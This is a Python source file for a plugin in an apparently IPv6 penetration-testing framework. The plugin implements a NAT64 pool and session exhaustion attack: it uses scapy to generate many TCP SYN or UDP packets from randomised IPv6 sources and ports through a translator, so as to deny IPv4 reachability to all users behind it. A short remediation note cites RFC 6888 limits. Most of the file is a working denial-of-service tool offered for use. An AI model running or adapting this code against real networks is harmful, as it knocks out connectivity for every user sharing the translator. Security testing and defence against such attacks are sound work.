"""NAT64 state / pool exhaustion (survey 3.1).

Root cause: a stateful NAT64 creates a binding for every distinct IPv6 (source address,
source port) it sees, consuming an IPv4 transport-address slot and session memory, and
bindings are created ONLY from the IPv6 side (RFC 6146 Sec 5.3). An IPv6-side attacker
that sprays many distinct sources/ports (or half-open TCP) through the translator fills
its pool; because NAT64 is provider-side, every IPv6-only user behind it then loses IPv4
reachability. A correct NAT64 should return ICMPv6 Destination Unreachable (code 3) when
it can no longer allocate - a defender-visible signal.
"""
from __future__ import annotations

import random

from scapy.layers.inet import TCP, UDP
from scapy.layers.inet6 import IPv6
from scapy.packet import Raw

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class PoolExhaust(AttackPlugin):
    id = "nat64-pool-exhaust"
    name = "NAT64 pool / session exhaustion"
    category = "nat64"
    aliases = ("nat64-exhaust", "pool-exhaust")
    description = (
        "Spray many distinct IPv6 source address/port flows through a NAT64 translator to "
        "exhaust its IPv4 pool and session table, denying IPv4 to all users behind it."
    )
    survey_ref = "3.1"
    rfc_refs = ("RFC 6146 Sec 5.3", "RFC 6888")
    efficacy = (
        "Only where the NAT64 IPv4 pool and session table are bounded and lack per-source "
        "limits (RFC 6888); needs many distinct flows and bandwidth."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("prefix", "NAT64 prefix (Pref64::/96) to route through",
                         default="64:ff9b::/96"),
            PluginOption("v4-dst", "IPv4 destination embedded in the NAT64 prefix",
                         default="8.8.8.8"),
            PluginOption("src-prefix", "our IPv6 prefix to randomise flow sources within",
                         default="2001:db8:aaaa::/64"),
            PluginOption("gateway", "on-link next-hop (NAT64/router) IPv6 to send via; "
                         "defaults to resolving the synthesised destination", default=None),
            PluginOption("proto", "flow type", default="tcp-syn", choices=["tcp-syn", "udp"]),
            PluginOption("dport", "destination port", default=80, type=int),
            PluginOption("num", "number of distinct flows to open", default=1000, type=int),
            PluginOption("router-mac", "explicit next-hop MAC (skips ND resolution)", default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        prefix = ctx.opt("prefix", "64:ff9b::/96")
        dst6 = wire.embed_ipv4(prefix, ctx.opt("v4-dst", "8.8.8.8"))
        src_prefix = ctx.opt("src-prefix", "2001:db8:aaaa::/64")
        num = max(1, int(ctx.opt("num", 1000)))
        dport = int(ctx.opt("dport", 80))
        is_syn = ctx.opt("proto", "tcp-syn") == "tcp-syn"

        nexthop = ctx.opt("gateway") or dst6
        nmac = wire.peer_mac(nexthop, ctx.interface,
                             sending=ctx.mode.sends_packets, explicit=ctx.opt("router-mac"))

        pkts = []
        for _ in range(num):
            src6 = wire.random_host(src_prefix)
            sport = random.randint(1024, 65535)
            l4 = (TCP(sport=sport, dport=dport, flags="S") if is_syn
                  else UDP(sport=sport, dport=dport) / Raw(b"\x00" * 8))
            pkts.append(wire.ether_for(dst6, src_mac, nmac) / IPv6(src=src6, dst=dst6, hlim=64) / l4)
        return pkts

    def remediation(self) -> str:
        return (
            "Apply RFC 6888 CGN limits: cap bindings/ports per IPv6 source (or per /64), "
            "rate-limit new mappings, and drop (not evict) at the limit. Monitor binding "
            "creation rate per source and SYN-without-completion ratio."
        )
